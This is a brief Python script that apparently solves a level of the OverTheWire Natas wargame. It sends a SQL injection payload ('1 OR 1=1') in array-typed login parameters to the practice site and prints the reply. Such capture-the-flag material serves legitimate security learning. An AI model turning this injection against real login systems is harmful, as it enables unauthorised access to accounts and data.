import requests

URL = "http://natas30.natas.labs.overthewire.org"
AUTH = ("natas30", "<password>")

USERNAME = ['1', 1]
PASSWORD = ['1 OR 1=1', 4]

def try_login(username, password):
    data = {"username": username, "password": password}
    response = requests.post(url=URL, auth=AUTH, data=data)
    print(response.text)

try_login(USERNAME, PASSWORD)







